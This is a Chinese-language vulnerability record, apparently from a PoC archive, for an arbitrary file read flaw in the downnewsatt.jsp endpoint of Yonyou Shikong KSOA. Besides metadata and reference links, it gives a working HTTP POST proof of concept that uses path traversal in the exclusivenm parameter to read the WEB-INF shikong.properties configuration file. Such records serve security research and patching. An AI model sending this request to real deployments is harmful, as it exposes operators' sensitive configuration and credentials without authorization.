---
title: 用友时空KSOA downnewsatt.jsp 存在任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: 用友
product: 用友时空KSOA
published: '2025-11-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10360.html
biupoc_url: https://poc.biu.life/ti/LqSilt6Ll0GLyqYZY-4qatPtBHCXU7xL6GsKZ6w7XGTjYBd5lZ_fZY89bGytm75hzSoBcNFCHYzeRle3msCmad7c0JS26t4dj-tMO-GZh2ORyDxaXUnoWukv
references:
- https://www.ddpoc.com/DVB-2025-10360.html
- https://cn-sec.com/archives/4850911.html
- https://security.zone.ci/secarticles/wx/480768.html
- https://www.gm7.org/archives/24325
- https://cn-sec.com/archives/tag/downnewsatt-jsp
- https://stack.chaitin.com/techblog/detail/180
- https://download.xray.cool/vul/453vul.pdf
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_636.html
---

# 用友时空KSOA downnewsatt.jsp 存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LqSilt6Ll0GLyqYZY-4qatPtBHCXU7xL6GsKZ6w7XGTjYBd5lZ_fZY89bGytm75hzSoBcNFCHYzeRle3msCmad7c0JS26t4dj-tMO-GZh2ORyDxaXUnoWukv) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：用友时空KSOA
- **收录日期**：2025-11-20
- **PoC 状态**：Public

## 描述

用友时空KSOA downnewsatt.jsp 存在任意文件读取漏洞，攻击者可获取系统内部配置文件敏感信息

## PoC

```http
POST /newspublish/downnewsatt.jsp HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

exclusivenm=../../WEB-INF/classes/shikong.properties
```

独立文件：[`pocs/2025/2025_用友时空ksoa-downnewsatt-jsp-存在任意文件读取漏洞.http`](../../pocs/2025/2025_用友时空ksoa-downnewsatt-jsp-存在任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10360.html
- https://cn-sec.com/archives/4850911.html
- https://security.zone.ci/secarticles/wx/480768.html
- https://www.gm7.org/archives/24325
- https://cn-sec.com/archives/tag/downnewsatt-jsp
- https://stack.chaitin.com/techblog/detail/180
- https://download.xray.cool/vul/453vul.pdf
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_636.html
